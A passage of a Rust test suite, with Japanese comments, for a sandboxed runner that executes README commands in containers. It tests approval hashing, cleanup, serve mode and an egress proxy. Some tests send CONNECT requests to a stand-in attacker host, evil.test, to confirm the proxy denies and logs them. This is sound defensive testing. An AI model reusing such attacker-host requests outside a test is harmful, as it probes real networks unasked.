        let sum = r.summary();
        assert!(!sum.contains('\x1b') && !sum.contains('\r') && !sum.contains('\u{202e}'), "{sum:?}");
        assert!(sum.contains("コンテナを消して"), "後ろの結果の行は、消されない");
        // 記録（DB）は、生のまま残す（証拠のため）。表示だけを安全にする
        assert!(db.list_run_commands(r.run_id.unwrap()).unwrap()[0].stderr_tail.contains('\x1b'));
    }

    fn serve_prepared(item: i64) -> Prepared {
        // 0 = 準備（pip install tinyslug）、1 = サーバー
        prepare(item, None, &entries(), &[0, 1]).unwrap().with_serve(ServeOpts { host_port: 18080, container_port: 8000 }, &[]).unwrap()
    }

    fn fast() -> Limits {
        Limits { ready_timeout: Duration::from_millis(40), poll: Duration::from_millis(5), ..Limits::default() }
    }

    #[test]
    fn serve_runs_setup_first_then_starts_the_last_command_in_the_background() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().server_log = "Starting development server".into();
        let p = serve_prepared(item);
        let seen = std::cell::RefCell::new(String::new());
        let probe = |_: u16| true;
        let hold = |url: &str, log: &str, _: &dyn Fn() -> bool, _: Duration| {
            *seen.borrow_mut() = format!("{url} / {log}");
            StopReason::User
        };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &p, &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str(), r.executed), ("ok", "deleted", 1));
        assert_eq!(r.url.as_deref(), Some("http://127.0.0.1:18080/"));
        assert_eq!(r.stop_reason.as_deref(), Some("user"));
        assert!(r.summary().contains("サーバー: http://127.0.0.1:18080/（止めた理由: user）"), "{}", r.summary());
        assert_eq!(*seen.borrow(), "http://127.0.0.1:18080/ / Starting development server");
        let st = iso.state.lock().unwrap();
        assert_eq!(st.exec_argvs.len(), 1, "前面で実行するのは、準備だけ");
        assert_eq!(st.background_argvs, vec![vec!["pip".to_string(), "install".into(), "markitdown[all]".into()]]);
        assert_eq!(st.published, vec![Some(Publish { host_port: 18080, container_port: 8000 })]);
        assert!(st.containers.is_empty(), "片付けた");
        drop(st);
        let row = db.get_run(r.run_id.unwrap()).unwrap().unwrap();
        assert_eq!((row.mode.as_str(), row.published_port, row.stop_reason.as_deref()), ("serve", Some(18080), Some("user")));
        assert!(row.ready_ms.is_some() && row.server_log_tail.unwrap().contains("Starting"));
    }

    #[test]
    fn a_server_run_saves_the_port_and_added_arguments_as_the_next_suggestion() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let extra = vec!["--host".to_string(), "0.0.0.0".to_string()];
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap().with_serve(ServeOpts { host_port: 18080, container_port: 8000 }, &extra).unwrap();
        let probe = |_: u16| true;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::User;
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        assert_eq!(db.last_served_input(item).unwrap(), None);
        execute_with(&db, &iso, &p, &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!(db.last_served_input(item).unwrap(), Some((8000, extra)));
    }

    #[test]
    fn only_docker_commands_ask_for_a_nested_docker_container() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let e = vec![entry(0, "docker run nginx")];
        execute(&db, &iso, &prepare(item, None, &e, &[0]).unwrap(), &Limits::default(), &yes).unwrap();
        execute(&db, &iso, &prepare(item, None, &entries(), &[0]).unwrap(), &Limits::default(), &yes).unwrap();
        assert_eq!(iso.state.lock().unwrap().nested, [true, false]);
    }

    #[test]
    fn only_docker_waits_as_long_as_one_command_for_the_server_to_reply() {
        let limits = Limits { ready_timeout: Duration::from_secs(120), per_command: Duration::from_secs(600), ..Limits::default() };
        assert_eq!(limits.ready_limit(DOCKER_IMAGE), Duration::from_secs(600));
        assert_eq!(limits.ready_limit("python:3.12-slim"), Duration::from_secs(120));
        let serve = ServeOpts { host_port: 18080, container_port: 3000 };
        let docker = prepare(1, None, &[entry(0, "docker compose up -d")], &[0]).unwrap().with_serve(serve, &[]).unwrap();
        assert!(approval_text(&docker, "fake", true, &limits).contains("応答まで 600 秒"));
        let python = prepare(1, None, &entries(), &[0]).unwrap().with_serve(serve, &[]).unwrap();
        assert!(approval_text(&python, "fake", true, &limits).contains("応答まで 120 秒"));
    }

    /// サーバー型で `--allow` を付けた実行: 承認の画面に「中継の宛先」が出て、準備にもサーバーの起動にも宛先が渡り、
    /// 動かし続ける間は中継が生きていて、終わると止まり、記録が残る
    #[test]
    fn serve_with_a_pressed_button_passes_the_proxy_to_setup_and_server_and_stops_it_afterwards() {
        use std::io::{Read, Write};
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = serve_prepared(item).with_egress(&[egress::Tool::Pip]);
        assert_ne!(p.hash, serve_prepared(item).hash);
        assert_eq!(p.hash, p.expected_hash());
        let probe = |_: u16| true;
        let denied_during_hold = std::cell::RefCell::new(String::new());
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| {
            // 動かし続ける間: 中継は生きている（コンテナの代わりに、拒否される宛先へ要求を送る）
            let addr = iso.state.lock().unwrap().exec_proxy.expect("動かし続ける間は、宛先が設定されている");
            let mut s = std::net::TcpStream::connect(addr).unwrap();
            s.write_all(b"CONNECT evil.test:443 HTTP/1.1\r\n\r\n").unwrap();
            let mut b = Vec::new();
            let _ = s.read_to_end(&mut b);
            *denied_during_hold.borrow_mut() = String::from_utf8_lossy(&b).lines().next().unwrap_or("").to_string();
            StopReason::User
        };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let seen = std::cell::RefCell::new(String::new());
        let confirm = |t: &str| -> Result<bool> {
            *seen.borrow_mut() = t.to_string();
            Ok(true)
        };
        let r = execute_with(&db, &iso, &p, &fast(), &confirm, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("ok", "deleted"), "{:?}", r.error);
        let text = seen.borrow().clone();
        assert!(text.contains("中継の宛先") && text.contains("pip … pypi.org / files.pythonhosted.org") && text.contains("公開するポート"), "{text}");
        assert_eq!(*denied_during_hold.borrow(), "HTTP/1.1 403 Forbidden");
        let st = iso.state.lock().unwrap();
        let addr = st.exec_proxies[0].expect("準備の exec に、宛先が渡る");
        assert_eq!(st.background_proxies, [Some(addr)], "サーバーの起動にも、同じ宛先が渡る");
        assert!(st.exec_proxy.is_none(), "終わったら、宛先の設定は外れる");
        drop(st);
        let t = std::time::Instant::now();
        while std::net::TcpStream::connect_timeout(&addr, Duration::from_millis(200)).is_ok() && t.elapsed() < Duration::from_secs(3) {
            std::thread::sleep(Duration::from_millis(50));
        }
        assert!(std::net::TcpStream::connect_timeout(&addr, Duration::from_millis(200)).is_err(), "終わったら、中継は止まる");
        let rec = db.run_egress(r.run_id.unwrap()).unwrap().expect("記録が残る");
        assert_eq!(rec.tools, ["pip"]);
        assert!(rec.entries.iter().any(|e| e.host == "evil.test" && e.verdict == "deny"), "{:?}", rec.entries);
    }

    #[test]
    fn serve_that_never_answers_fails_with_the_log_and_still_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().server_log = "ModuleNotFoundError: no module named app".into();
        let probe = |_: u16| false;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| -> StopReason { panic!("応答していないのに、待ちに入った") };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("failed", "deleted"));
        assert!(r.url.is_none());
        assert!(r.error.as_deref().unwrap().contains("HTTP の返事をしませんでした"));
        assert!(r.summary().contains("| ModuleNotFoundError"), "{}", r.summary());
        let row = db.get_run(r.run_id.unwrap()).unwrap().unwrap();
        assert_eq!((row.stop_reason.as_deref(), row.ready_ms), (Some("not_ready"), None));
    }

    fn ok_hooks_user_stop() -> (impl Fn(u16) -> bool, impl Fn(&str, &str, &dyn Fn() -> bool, Duration) -> StopReason) {
        (|_: u16| true, |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::User)
    }

    #[test]
    fn a_failed_server_start_is_a_failure_that_is_recorded_and_cleaned_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().fail_background = true;
        let (probe, hold) = ok_hooks_user_stop();
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("failed", "deleted"));
        assert!(r.error.as_deref().unwrap().contains("サーバーを起動できませんでした") && r.url.is_none());
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().stop_reason.as_deref(), Some("start_failed"));
        assert!(iso.state.lock().unwrap().containers.is_empty());
    }

    #[test]
    fn an_interrupt_while_waiting_for_the_server_aborts_and_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().interrupt_after_execs = Some(0); // 準備なし（サーバーだけ）→ 待ちに入った時点で、中断が立っている
        let p = prepare(item, None, &entries(), &[1]).unwrap().with_serve(ServeOpts { host_port: 18080, container_port: 8000 }, &[]).unwrap();
        let probe = |_: u16| false;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| -> StopReason { panic!("待ちに入ってはいけない") };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &p, &Limits::default(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("aborted", "deleted"));
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().stop_reason.as_deref(), Some("interrupted"));
    }

    #[test]
    fn a_failed_setup_never_starts_the_server() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::exit(1, "ERROR: no matching distribution")].into();
        let (probe, hold) = ok_hooks_user_stop();
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str(), r.executed), ("failed", "deleted", 1));
        assert!(iso.state.lock().unwrap().background_argvs.is_empty(), "サーバーは、起動しない");
        assert!(r.url.is_none() && r.failed_output.as_deref().unwrap().contains("no matching distribution"));
        assert!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().stop_reason.is_none());
    }

    #[test]
    fn the_overall_limit_caps_how_long_the_server_is_held() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let probe = |_: u16| true;
        let got = std::cell::Cell::new(Duration::ZERO);
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, max: Duration| {
            got.set(max);
            StopReason::Time
        };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let limits = Limits { total: Duration::from_secs(5), hold_max: Duration::from_secs(600), ..fast() };
        execute_with(&db, &iso, &serve_prepared(item), &limits, &yes, Some(&hooks)).unwrap();
        assert!(got.get() <= Duration::from_secs(5) && got.get() > Duration::ZERO, "{:?}", got.get());
        // 継続の上限のほうが短ければ、そちら
        let limits2 = Limits { total: Duration::from_secs(1800), hold_max: Duration::from_secs(7), ..fast() };
        execute_with(&db, &FakeIsolation::new(), &serve_prepared(item), &limits2, &yes, Some(&hooks)).unwrap();
        assert_eq!(got.get(), Duration::from_secs(7));
    }

    #[test]
    fn an_unreadable_log_is_reported_with_its_reason_not_as_an_empty_log() {
        let (db, item) = setup();
        // 起動しなかったとき: 空の欄ではなく、読めなかった理由が出る
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().fail_log_read = true;
        let probe = |_: u16| false;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| -> StopReason { panic!() };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("failed", "deleted"));
        assert!(r.summary().contains("サーバーのログを読めませんでした"), "{}", r.summary());
        assert!(iso.state.lock().unwrap().containers.is_empty(), "ログが読めなくても、コンテナは消す");
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().status, "failed", "実行中のままにしない");
        // 動いたあとで読めなかったとき: 先に読めたログを残し、読めなかったと知らせる
        let iso2 = FakeIsolation::new();
        iso2.state.lock().unwrap().server_log = "first log".into();
        let probe2 = |_: u16| true;
        let st = &iso2.state;
        let hold2 = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| {
            st.lock().unwrap().fail_log_read = true; // 止めたあとの読み取りだけ失敗させる
            StopReason::User
        };
        let h2 = ServeHooks { probe: &probe2, hold: &hold2 };
        let r2 = execute_with(&db, &iso2, &serve_prepared(item), &fast(), &yes, Some(&h2)).unwrap();
        assert_eq!((r2.status.as_str(), r2.cleanup.as_str()), ("ok", "deleted"));
        assert!(iso2.state.lock().unwrap().containers.is_empty());
        assert_eq!(db.get_run(r2.run_id.unwrap()).unwrap().unwrap().status, "ok");
        assert!(r2.error.as_deref().unwrap().contains("読めませんでした"), "{:?}", r2.error);
        assert!(db.get_run(r2.run_id.unwrap()).unwrap().unwrap().server_log_tail.unwrap().contains("first log"));
    }

    #[test]
    fn a_failure_to_save_the_server_result_is_shown_and_cleanup_still_runs() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let probe = |_: u16| true;
        let dbr = &db;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| {
            // 結果の保存で失敗させる（列を壊す）
            dbr.raw().execute_batch("ALTER TABLE runs RENAME COLUMN stop_reason TO stop_reason_x;").unwrap();
            StopReason::User
        };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!(r.cleanup, "deleted", "片付けは続く");
        assert!(iso.state.lock().unwrap().containers.is_empty());
        assert_eq!(r.status, "failed");
        assert!(r.error.as_deref().unwrap().contains("サーバーの結果を記録できませんでした"), "{:?}", r.error);
    }

    #[test]
    fn ready_is_recorded_before_the_server_is_stopped_so_a_window_can_show_it_running() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let probe = |_: u16| true;
        let seen = std::cell::RefCell::new(None);
        let dbr = &db;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| {
            let id = dbr.list_runs(item).unwrap()[0];
            let r = dbr.get_run(id).unwrap().unwrap();
            *seen.borrow_mut() = Some((r.status, r.mode, r.ready_ms.is_some(), r.finished_at.is_some(), r.stop_reason));
            StopReason::User
        };
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        // 動かしている間: 実行中・サーバー型・応答済み・まだ終わっていない・止めた理由なし
        assert_eq!(seen.borrow().clone().unwrap(), ("running".to_string(), "serve".to_string(), true, false, None));
    }

    #[test]
    fn serve_that_dies_while_held_is_a_failure() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let probe = |_: u16| true;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::Died;
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        let r = execute_with(&db, &iso, &serve_prepared(item), &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!((r.status.as_str(), r.stop_reason.as_deref(), r.cleanup.as_str()), ("failed", Some("died"), "deleted"));
        // 時間の上限で止めたのは、失敗ではない
        let hold2 = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::Time;
        let h2 = ServeHooks { probe: &probe, hold: &hold2 };
        let r2 = execute_with(&db, &FakeIsolation::new(), &serve_prepared(item), &fast(), &yes, Some(&h2)).unwrap();
        assert_eq!((r2.status.as_str(), r2.stop_reason.as_deref()), ("ok", Some("time")));
    }

    #[test]
    fn serve_needs_hooks_and_an_approval_and_its_port_is_part_of_the_hash() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = serve_prepared(item);
        // ホスト側の働きが無ければ、何も作らない
        assert!(execute_with(&db, &iso, &p, &fast(), &yes, None).is_err());
        assert!(iso.state.lock().unwrap().calls.is_empty() && db.list_runs(item).unwrap().is_empty());
        let probe = |_: u16| true;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::User;
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        // 承認されなければ、何も作らない
        let no = |_: &str| -> Result<bool> { Ok(false) };
        assert_eq!(execute_with(&db, &iso, &p, &fast(), &no, Some(&hooks)).unwrap().status, "declined");
        assert!(iso.state.lock().unwrap().calls.is_empty());
        // 承認のあとで、公開するポートが書き換わったら、実行しない
        let mut tampered = p.clone();
        tampered.serve = Some(ServeOpts { host_port: 18081, container_port: 8000 });
        let e = execute_with(&db, &iso, &tampered, &fast(), &yes, Some(&hooks)).unwrap_err().to_string();
        assert!(e.contains("承認した内容"), "{e}");
        assert!(iso.state.lock().unwrap().published.is_empty());
        // ポートが違えば、目印も違う
        let q = prepare(item, None, &entries(), &[0, 1]).unwrap().with_serve(ServeOpts { host_port: 18081, container_port: 8000 }, &[]).unwrap();
        assert_ne!(p.hash, q.hash);
        assert!(prepare(item, None, &entries(), &[0]).unwrap().with_serve(ServeOpts { host_port: 80, container_port: 8000 }, &[]).is_err());
    }

    #[test]
    fn the_approval_text_states_the_published_port_only_for_serve() {
        let (_db, item) = setup();
        let t = approval_text(&serve_prepared(item), "fake", true, &Limits::default());
        assert!(t.contains("127.0.0.1:18080 → コンテナの 8000") && t.contains("サーバーとして起動") && t.contains("別の機器からは、未確認"), "{t}");
        let plain = approval_text(&prepare(item, None, &entries(), &[0]).unwrap(), "fake", true, &Limits::default());
        assert!(!plain.contains("公開するポート") && plain.contains("ポートは、渡しません"), "{plain}");
    }

    #[test]
    fn serve_args_are_appended_shown_hashed_and_passed_as_is() {
        let (db, item) = setup();
        let extra: Vec<String> = ["web", "--host", "0.0.0.0", "--no-browser"].iter().map(|s| s.to_string()).collect();
        let base = serve_prepared(item);
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap().with_serve(ServeOpts { host_port: 18080, container_port: 8000 }, &extra).unwrap();
        // サーバーのコマンドにだけ足される（準備のコマンドは、そのまま）
        assert_eq!(p.commands[0], base.commands[0]);
        assert_eq!(p.commands[1].len(), base.commands[1].len() + 4);
        assert!(p.displays[1].ends_with("web --host 0.0.0.0 --no-browser"), "{}", p.displays[1]);
        assert_ne!(p.hash, base.hash, "足した引数も、承認の目印に入る");
        // 承認の画面に、README との違いが出る。足さなければ、出ない
        let t = approval_text(&p, "fake", true, &Limits::default());
        assert!(t.contains("あなたが足した引数があります: web --host 0.0.0.0 --no-browser") && t.contains("README のコマンドとは違います"), "{t}");
        assert!(!approval_text(&base, "fake", true, &Limits::default()).contains("あなたが足した引数"));
        // 戻ってこないことの知らせは、サーバーとして起動しないときだけ
        let direct = Prepared { serve: None, ..base.clone() };
        assert!(approval_text(&direct, "fake", true, &Limits::default()).contains("戻ってきません"));
        assert!(!t.contains("戻ってきません"), "{t}");
        // 承認のあとで、足した引数が書き換わったら、実行しない
        let mut tampered = p.clone();
        tampered.commands[1].push("--evil".into());
        let iso = FakeIsolation::new();
        let probe = |_: u16| true;
        let hold = |_: &str, _: &str, _: &dyn Fn() -> bool, _: Duration| StopReason::User;
        let hooks = ServeHooks { probe: &probe, hold: &hold };
        assert!(execute_with(&db, &iso, &tampered, &fast(), &yes, Some(&hooks)).is_err());
        // 実行では、そのまま、バックグラウンドの引数になる
        execute_with(&db, &iso, &p, &fast(), &yes, Some(&hooks)).unwrap();
        assert_eq!(iso.state.lock().unwrap().background_argvs[0], p.commands[1]);
    }

    #[test]
    fn pick_host_port_avoids_a_taken_port_and_never_returns_a_privileged_one() {
        let l = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let taken = l.local_addr().unwrap().port();
        let got = pick_host_port(taken).unwrap();
        assert!(got != taken && got >= 1024);
        assert!(pick_host_port(80).unwrap() >= 1024);
    }

    #[test]
    fn failure_excerpt_prefers_stderr_then_stdout_and_keeps_only_the_tail() {
        assert_eq!(failure_excerpt("out", "err\n").as_deref(), Some("err"));
        assert_eq!(failure_excerpt("only out\n", "").as_deref(), Some("only out"));
        assert!(failure_excerpt("  \n", " ").is_none());
        let long = "x".repeat(5000);
        let e = failure_excerpt("", &long).unwrap();
        assert!(e.contains("先頭の") && e.ends_with(&"x".repeat(100)) && e.chars().count() < 1700);
    }

    #[test]
    fn success_has_no_failure_output_in_the_summary() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert!(r.failed_output.is_none() && !r.summary().contains("失敗したコマンドの出力"));
    }

    #[test]
    fn timeout_is_a_failure_and_recorded() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::timeout()].into();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("failed", "deleted"));
        let cmds = db.list_run_commands(r.run_id.unwrap()).unwrap();
        assert!(cmds[0].timed_out && cmds[0].exit_code.is_none());
        assert!(r.error.unwrap().contains("時間切れ"));
    }

    #[test]
    fn backend_error_aborts_and_still_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [Err("接続が切れた".to_string())].into();
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str(), r.executed), ("aborted", "deleted", 0));
        assert!(r.error.unwrap().contains("接続が切れた"));
    }

    #[test]
    fn create_failure_records_failed_and_attempts_cleanup() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().fail_create = true;
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.executed), ("failed", 0));
        assert!(iso.state.lock().unwrap().calls.iter().any(|c| c.starts_with("delete ")), "作れなくても、片付けは試みる");
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().status, "failed");
    }

    #[test]
    fn network_creation_failure_fails_the_run_without_creating_a_container_and_still_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().fail_network_create = true;
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.executed, r.cleanup.as_str()), ("failed", 0, "deleted"), "{:?}", r);
        assert!(r.error.as_deref().unwrap().contains("外へ出られないネットワークを作れませんでした"), "{:?}", r.error);
        let st = iso.state.lock().unwrap();
        assert!(!st.calls.iter().any(|c| c.starts_with("create ")), "ネットワークが無いまま、コンテナは作らない: {:?}", st.calls);
        assert!(st.calls.iter().any(|c| c.starts_with("network-delete ")), "作れなくても、片付けは試みる");
        drop(st);
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().status, "failed");
    }

    /// ボタンを押さない実行は、中継も起動せず、ゲートウェイも調べず、環境変数も渡さない
    #[test]
    fn without_a_pressed_button_there_is_no_proxy_no_gateway_lookup_and_no_environment() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        assert!(p.egress.is_empty());
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!(r.status, "ok");
        let st = iso.state.lock().unwrap();
        assert_eq!(st.exec_proxies, [None]);
        assert!(!st.calls.iter().any(|c| c.starts_with("network-gateway")), "{:?}", st.calls);
    }

    /// 押したボタンの実行: ゲートウェイで中継を起動し、その宛先を渡す。終わると、中継は止まる。許可は、押した道具の宛先だけ
    #[test]
    fn a_pressed_button_starts_a_proxy_at_the_gateway_passes_its_address_and_stops_it_afterwards() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        let p = prepare(item, None, &entries(), &[0]).unwrap().with_egress(&[egress::Tool::Npm, egress::Tool::Pip, egress::Tool::Pip]);
        assert_eq!(p.egress, [egress::Tool::Pip, egress::Tool::Npm], "重なりは除き、決まった順");
        let plain = prepare(item, None, &entries(), &[0]).unwrap();
        assert_ne!(p.hash, plain.hash, "承認の目印に、開けた道が入る");
        assert_eq!(p.hash, p.expected_hash());
        assert_ne!(p.hash, plain.clone().with_egress(&[egress::Tool::Pip]).hash);
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!(r.status, "ok");
        let addr = {
            let st = iso.state.lock().unwrap();
            assert_eq!(st.calls.iter().filter(|c| c.starts_with("network-gateway")).count(), 1);
            st.exec_proxies[0].expect("宛先が渡される")
        };
        assert!(addr.ip().is_loopback() && addr.port() != 0, "試験では、ゲートウェイの代わりにループバック: {addr}");
        // 実行が終わったあとは、待ち受けが無い
        let t = std::time::Instant::now();
        let mut refused = false;
        while t.elapsed() < Duration::from_secs(3) {
            if std::net::TcpStream::connect_timeout(&addr, Duration::from_millis(200)).is_err() {
                refused = true;
                break;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        assert!(refused, "実行が終わったら、中継は止まる");
    }

    /// 実行の間に中継へ届いた要求が、実行の記録として保存される（拒否だけ。許可は egress.rs の試験で確かめている）。
    /// ボタンを押さない実行は、記録を作らない
    #[test]
    fn the_proxy_log_of_a_pressed_run_is_saved_with_the_run_and_an_unpressed_run_saves_nothing() {
        use std::io::{Read, Write};
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().on_exec = Some(std::sync::Arc::new(|addr| {
            let addr = addr.expect("中継の宛先が渡されている");
            for req in ["CONNECT evil.test:443 HTTP/1.1\r\n\r\n", "CONNECT evil.test:443 HTTP/1.1\r\n\r\n", "CONNECT pypi.org:22 HTTP/1.1\r\n\r\n", "GET http://x.test/ HTTP/1.1\r\n\r\n"] {
                let mut s = std::net::TcpStream::connect(addr).unwrap();
                s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
                s.write_all(req.as_bytes()).unwrap();
                let mut b = Vec::new();
                let _ = s.read_to_end(&mut b);
                assert!(String::from_utf8_lossy(&b).starts_with("HTTP/1.1 40"), "拒否される");
            }
        }));
        let p = prepare(item, None, &entries(), &[0]).unwrap().with_egress(&[egress::Tool::Pip, egress::Tool::Npm]);
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!(r.status, "ok", "{:?}", r.error);
        let rec = db.run_egress(r.run_id.unwrap()).unwrap().expect("ボタンを押した実行は、記録がある");
        assert_eq!(rec.tools, ["pip", "npm"]);
        assert_eq!(rec.dropped, 0);
        let find = |host: &str, port: i64| rec.entries.iter().find(|e| e.host == host && e.port == port).unwrap_or_else(|| panic!("{host}:{port} が無い: {:?}", rec.entries));
        let e = find("evil.test", 443);
        assert_eq!((e.verdict.as_str(), e.count), ("deny", 2), "同じ宛先は 1 件にまとめて数える");
        assert_eq!(find("pypi.org", 22).verdict, "deny", "許可したホストでも、443 以外は拒否");
        assert!(rec.entries.iter().all(|e| e.verdict == "deny"));
        assert!(rec.entries.iter().any(|e| e.host == "x.test"), "CONNECT 以外も、拒否として残る: {:?}", rec.entries);

        // 押さない実行: 記録を作らない
        let iso2 = FakeIsolation::new();
        let plain = prepare(item, None, &entries(), &[0]).unwrap();
        let r2 = execute(&db, &iso2, &plain, &Limits::default(), &yes).unwrap();
        assert_eq!(db.run_egress(r2.run_id.unwrap()).unwrap(), None);
    }

    #[test]
    fn when_the_gateway_cannot_be_found_nothing_goes_out_and_no_container_is_made() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().fail_gateway = true;
        let p = prepare(item, None, &entries(), &[0]).unwrap().with_egress(&[egress::Tool::Pip]);
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str()), ("failed", "deleted"));
        assert!(r.error.as_deref().unwrap_or("").contains("外へ出る道（中継）を用意できませんでした"), "{:?}", r.error);
        let st = iso.state.lock().unwrap();
        assert!(st.exec_proxies.is_empty(), "コマンドは 1 つも実行していない");
        assert!(st.containers.is_empty() && st.networks.is_empty(), "コンテナもネットワークも消えている");
    }

    #[test]
    fn a_leftover_network_is_detected_reported_and_retried_once() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().leak_network = true;
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let limits = Limits { cleanup_retry_wait: Duration::ZERO, ..Limits::default() };
        let r = execute(&db, &iso, &p, &limits, &yes).unwrap();
        assert_eq!(r.cleanup, "leftover", "コンテナが消えても、ネットワークが残れば、残りとして扱う");
        let name = format!("mrtrial-{}", r.run_id.unwrap());
        let sum = r.summary();
        assert!(sum.contains("残っている可能性") && sum.contains(&format!("container network delete {name}")), "{sum}");
        let net_deletes = iso.state.lock().unwrap().calls.iter().filter(|c| c.starts_with("network-delete ")).count();
        assert_eq!(net_deletes, 2, "1 回だけ、やり直す");
        assert_eq!(db.get_run(r.run_id.unwrap()).unwrap().unwrap().cleanup, "leftover");
        // 消せなかった理由が、実行の理由に残る（記録にも残る）
        let err = r.error.clone().expect("片付けできなかった理由が、エラーに残る");
